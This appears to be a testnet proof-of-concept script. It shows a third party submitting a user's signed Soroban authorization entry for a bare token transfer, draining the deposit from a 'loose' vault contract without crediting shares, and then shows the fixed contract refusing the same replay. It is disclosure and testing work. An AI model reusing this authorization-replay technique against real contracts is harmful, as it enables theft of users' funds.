// Shows a stray authorization being used on Stellar testnet, and the same attempt failing against
// the fixed contract. Creates its own accounts, funds them with friendbot and forgets the keys.
//
// Usage: node stray.mjs [DIR_WITH_WASM]   (default: ../../target/specimens)
import { createHash, randomBytes } from "node:crypto";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import {
  Address,
  Asset,
  Contract,
  Keypair,
  Networks,
  Operation,
  TransactionBuilder,
  authorizeEntry,
  nativeToScVal,
  rpc,
  scValToNative,
} from "@stellar/stellar-sdk";

const RPC_URL = "https://soroban-testnet.stellar.org";
const NETWORK = Networks.TESTNET; // Fixed on purpose. This demo must never run on mainnet.
const STROOPS = 10_000_000n; // 1 XLM
const wasmDir = process.argv[2] ?? fileURLToPath(new URL("../../target/specimens", import.meta.url));

const server = new rpc.Server(RPC_URL);
const user = Keypair.random();
const stranger = Keypair.random();
const xlm = Asset.native().contractId(NETWORK);
const userVal = new Address(user.publicKey()).toScVal();
const amount = nativeToScVal(STROOPS, { type: "i128" });

async function fund(key) {
  const response = await fetch(`https://friendbot.stellar.org/?addr=${key.publicKey()}`);
  if (!response.ok) throw new Error(`friendbot answered ${response.status}; try again later`);
}

async function build(operation, key) {
  const account = await server.getAccount(key.publicKey());
  return new TransactionBuilder(account, { fee: "2000000", networkPassphrase: NETWORK })
    .addOperation(operation)
    .setTimeout(60)
    .build();
}

async function send(operation, key) {
  const tx = await server.prepareTransaction(await build(operation, key));
  tx.sign(key);
  const sent = await server.sendTransaction(tx);
  if (sent.status === "ERROR") throw new Error("the network rejected the transaction");
  const done = await server.pollTransaction(sent.hash, { attempts: 30 });
  if (done.status !== "SUCCESS") throw new Error(`transaction ${sent.hash} ended as ${done.status}`);
  return { hash: sent.hash, value: done.returnValue };
}

async function read(contract, method, ...args) {
  const tx = await build(new Contract(contract).call(method, ...args), stranger);
  const result = await server.simulateTransaction(tx);
  if (rpc.Api.isSimulationError(result)) throw new Error(result.error);
  return scValToNative(result.result.retval);
}

async function deploy(name) {
  const wasm = readFileSync(join(wasmDir, `${name}.wasm`));
  const wasmHash = createHash("sha256").update(wasm).digest();
  await send(Operation.uploadContractWasm({ wasm }), stranger);
  const created = await send(
    Operation.createCustomContract({
      address: new Address(stranger.publicKey()),
      wasmHash,
      salt: randomBytes(32),
      constructorArgs: [new Address(xlm).toScVal()],
    }),
    stranger,
  );
  const id = scValToNative(created.value);
  console.log(`  contract  ${id}\n  wasm hash ${wasmHash.toString("hex")}`);
  return id;
}

async function attempt(name) {
  console.log(`\n${name}`);
  const vault = await deploy(name);
  const vaultVal = new Address(vault).toScVal();
  const state = async () => ({
    vault: await read(xlm, "balance", vaultVal),
    shares: await read(vault, "shares", userVal),
  });

  // A relayer pays the fee, so the user signs an authorization entry and not the transaction.
  const deposit = await build(new Contract(vault).call("deposit", userVal, amount), stranger);
  console.log(`  deposit   ${deposit.toXDR()}`);
  const simulated = await server.simulateTransaction(deposit, undefined, "record_allow_nonroot");
  if (rpc.Api.isSimulationError(simulated)) throw new Error(simulated.error);
  const { sequence } = await server.getLatestLedger();
  const signed = await authorizeEntry(simulated.result.auth[0], user, sequence + 100, NETWORK);

  // The stranger ignores the vault and submits only the transfer, with the user's signed entry.
  const transfer = Operation.invokeContractFunction({
    contract: xlm,
    function: "transfer",
    args: [userVal, vaultVal, amount],
    auth: [signed],
  });
  const before = await state();
  try {
    const { hash } = await send(transfer, stranger);
    console.log(`  transfer  accepted without the deposit`);
    console.log(`            https://stellar.expert/explorer/testnet/tx/${hash}`);
  } catch (error) {
    console.log(`  transfer  refused: ${String(error.message).split("\n")[0].slice(0, 120)}`);
  }
  const after = await state();
  console.log(`  vault     received ${after.vault - before.vault} stroops`);
  console.log(`  user      received ${after.shares - before.shares} shares`);
  return after.vault !== before.vault;
}

console.log("Funding two throwaway testnet accounts");
await Promise.all([fund(user), fund(stranger)]);
const loose = await attempt("vault_loose");
const tied = await attempt("vault_tied");
console.log(`\nloose vault lost the user's deposit: ${loose}; tied vault did: ${tied}`);
if (!loose || tied) process.exit(1);
